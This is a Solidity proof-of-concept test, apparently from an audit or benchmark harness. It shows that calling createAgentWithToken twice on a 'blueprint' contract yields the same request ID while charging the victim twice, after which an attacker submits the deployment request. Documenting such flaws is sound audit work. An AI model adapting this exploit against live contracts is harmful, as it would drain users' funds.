// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L00_r1 is ExhibitHarness {
    address private victim = address(0xB0B);
    address private attacker = address(0xA77);
    uint256 private constant COST = 100 ether;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, COST * 2);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _create(address user, string memory serverURL) private returns (bool ok, bytes32 reqId) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectId,
            "base64Proposal",
            address(0),
            serverURL,
            address(mockToken)
        );

        vm.prank(user);
        (ok, ) = address(blueprint).call(data);
        if (ok) {
            reqId = blueprint.getLatestDeploymentRequestID(user);
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        (bool ok1, bytes32 id1) = _create(victim, "url1");
        assertTrue(ok1, "first create failed");

        (bool ok2, bytes32 id2) = _create(victim, "url2");
        assertTrue(ok2, "second create failed");

        assertEq(id1, id2, "request ids differ");

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(projectId, id2);
        assertTrue(accepted, "submit failed");

        assertEq(mockToken.balanceOf(victim), 0, "victim did not pay twice");
    }
}
